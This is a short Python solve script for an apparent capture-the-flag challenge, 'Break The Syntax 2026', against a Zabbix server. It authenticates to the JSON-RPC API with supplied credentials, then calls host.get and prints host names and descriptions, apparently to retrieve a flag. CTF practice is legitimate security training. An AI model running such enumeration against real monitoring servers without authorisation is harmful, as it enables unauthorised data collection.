Script for solving the challenge:

```py
import requests, argparse


def authenticate(target, username, password):
    url = f"{target.rstrip('/')}/api_jsonrpc.php"
    data = {
        "jsonrpc": "2.0",
        "method": "user.login",
        "params": {"username": username, "password": password},
        "id": 1,
        "auth": None,
    }

    response = requests.post(
        url, json=data, headers={"Content-Type": "application/json"}
    )
    response.raise_for_status()
    result = response.json().get("result")

    return result


def solve(target, auth_token):
    url = f"{target.rstrip('/')}/api_jsonrpc.php"

    data = {
        "jsonrpc": "2.0",
        "method": "host.get",
        "params": {
            "output": ["hostid", "host", "description"],
            "tags": [],
        },
        "id": 2,
        "auth": auth_token,
    }

    response = requests.post(
        url, json=data, headers={"Content-Type": "application/json"}
    )
    response.raise_for_status()

    print(response.text)


def run(args):
    target = args.target[0]
    username = args.username[0]
    password = args.password[0]

    auth_token = authenticate(target, username, password)

    print(auth_token)

    solve(target, auth_token)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        prog="ZabbixBTS2026", description="Break The Syntax 2026 Zabbix"
    )

    parser.add_argument(
        "-t",
        "--target",
        type=str,
        nargs=1,
        help="Zabbix Host.",
        required=True,
    )

    parser.add_argument(
        "-u", "--username", type=str, nargs=1, help="Valid username.", required=True
    )
    parser.add_argument(
        "-p", "--password", type=str, nargs=1, help="Valid password.", required=True
    )

    args = parser.parse_args()

    run(args)
```
